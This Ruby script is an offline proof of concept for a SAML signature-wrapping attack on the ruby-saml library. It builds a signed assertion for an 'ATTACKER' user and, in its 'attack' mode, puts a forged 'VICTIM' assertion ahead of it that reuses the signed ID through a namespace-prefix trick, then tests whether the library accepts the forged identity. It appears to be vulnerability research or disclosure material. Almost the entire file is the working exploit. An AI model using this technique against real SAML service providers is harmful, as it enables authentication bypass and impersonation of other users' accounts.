# Offline proof: build an IdP-signed genuine assertion (ATTACKER), wrap a forged VICTIM
# assertion using the namespace-prefix-empty-uri differential, validate on the given ruby-saml version.
rsver = ARGV[0]   # "1.17.0" or "1.18.0"
mode  = ARGV[1]   # "conforming" or "attack"
gem 'rexml','3.2.6'; gem 'nokogiri','1.16.5'; gem 'ruby-saml', "=#{rsver}"
require 'nokogiri'; require 'openssl'; require 'base64'; require 'onelogin/ruby-saml'

A="urn:oasis:names:tc:SAML:2.0:assertion"; P="urn:oasis:names:tc:SAML:2.0:protocol"
DSIG="http://www.w3.org/2000/09/xmldsig#"; C14N="http://www.w3.org/2001/10/xml-exc-c14n#"
EXC=Nokogiri::XML::XML_C14N_EXCLUSIVE_1_0

key = OpenSSL::PKey::RSA.new(2048)
cert = OpenSSL::X509::Certificate.new
cert.version=2; cert.serial=1; cert.not_before=Time.now-3600; cert.not_after=Time.now+86400
cert.subject=cert.issuer=OpenSSL::X509::Name.parse("/CN=idp.test"); cert.public_key=key.public_key
cert.sign(key, OpenSSL::Digest::SHA256.new)
certb64 = Base64.strict_encode64(cert.to_der)

now=Time.now.utc; nb=(now-300).strftime("%Y-%m-%dT%H:%M:%SZ"); na=(now+300).strftime("%Y-%m-%dT%H:%M:%SZ")
issuer="http://idp.test/realm"

def c14n(node); node.canonicalize(Nokogiri::XML::XML_C14N_EXCLUSIVE_1_0); end

# Build a genuine assertion (ATTACKER) with enveloped signature, ID=ID_GEN
GID="ID_GEN"
inner = %Q{<saml:Assertion xmlns:saml="#{A}" ID="#{GID}" Version="2.0" IssueInstant="#{nb}"><saml:Issuer>#{issuer}</saml:Issuer><saml:Subject><saml:NameID>ATTACKER</saml:NameID><saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer"><saml:SubjectConfirmationData NotOnOrAfter="#{na}"/></saml:SubjectConfirmation></saml:Subject><saml:Conditions NotBefore="#{nb}" NotOnOrAfter="#{na}"/><saml:AuthnStatement AuthnInstant="#{nb}"><saml:AuthnContext><saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</saml:AuthnContextClassRef></saml:AuthnContext></saml:AuthnStatement></saml:Assertion>}

# digest over the assertion WITHOUT signature (enveloped) -> here assertion has no sig yet
adoc = Nokogiri::XML(inner){|c| c.strict}
digest = Base64.strict_encode64(OpenSSL::Digest::SHA256.digest(c14n(adoc.root)))
signed_info = %Q{<ds:SignedInfo xmlns:ds="#{DSIG}"><ds:CanonicalizationMethod Algorithm="#{C14N}"/><ds:SignatureMethod Algorithm="http://www.w3.org/2001/04/xmldsig-more#rsa-sha256"/><ds:Reference URI="##{GID}"><ds:Transforms><ds:Transform Algorithm="http://www.w3.org/2000/09/xmldsig#enveloped-signature"/><ds:Transform Algorithm="#{C14N}"/></ds:Transforms><ds:DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256"/><ds:DigestValue>#{digest}</ds:DigestValue></ds:Reference></ds:SignedInfo>}
si_doc = Nokogiri::XML(signed_info){|c| c.strict}
si_c14n = c14n(si_doc.root)
sigval = Base64.strict_encode64(key.sign(OpenSSL::Digest::SHA256.new, si_c14n))
sig = %Q{<ds:Signature xmlns:ds="#{DSIG}">#{signed_info}<ds:SignatureValue>#{sigval}</ds:SignatureValue><ds:KeyInfo><ds:X509Data><ds:X509Certificate>#{certb64}</ds:X509Certificate></ds:X509Data></ds:KeyInfo></ds:Signature>}
# insert signature after Issuer in genuine assertion
genuine = inner.sub("</saml:Issuer>", "</saml:Issuer>#{sig}")

forged = %Q{<saml:Assertion xmlns:e="" e:ID="#{GID}" Version="2.0" IssueInstant="#{nb}"><saml:Issuer>#{issuer}</saml:Issuer><saml:Subject><saml:NameID>VICTIM</saml:NameID><saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer"><saml:SubjectConfirmationData NotOnOrAfter="#{na}"/></saml:SubjectConfirmation></saml:Subject><saml:Conditions NotBefore="#{nb}" NotOnOrAfter="#{na}"/><saml:AuthnStatement AuthnInstant="#{nb}"><saml:AuthnContext><saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</saml:AuthnContextClassRef></saml:AuthnContext></saml:AuthnStatement></saml:Assertion>}

body = (mode=="attack") ? (forged+genuine) : genuine
resp = %Q{<samlp:Response xmlns:samlp="#{P}" xmlns:saml="#{A}" ID="ID_RESP" Version="2.0" IssueInstant="#{nb}" Destination="http://sp.test/acs"><saml:Issuer>#{issuer}</saml:Issuer><samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status>#{body}</samlp:Response>}

settings = OneLogin::RubySaml::Settings.new
settings.idp_cert = cert.to_pem
settings.assertion_consumer_service_url = "http://sp.test/acs"
settings.issuer = "http://sp.test/metadata"
settings.idp_entity_id = issuer
settings.sp_entity_id = "http://sp.test/metadata"
settings.security[:want_assertions_signed] = true
opts = { settings: settings, skip_recipient_check: true, allowed_clock_drift: 600 }
r = OneLogin::RubySaml::Response.new(Base64.strict_encode64(resp), opts)
valid = r.is_valid?
puts "rsver=#{rsver} mode=#{mode} is_valid?=#{valid} name_id=#{(r.name_id rescue 'ERR')} errors=#{r.errors.inspect[0,200]}"
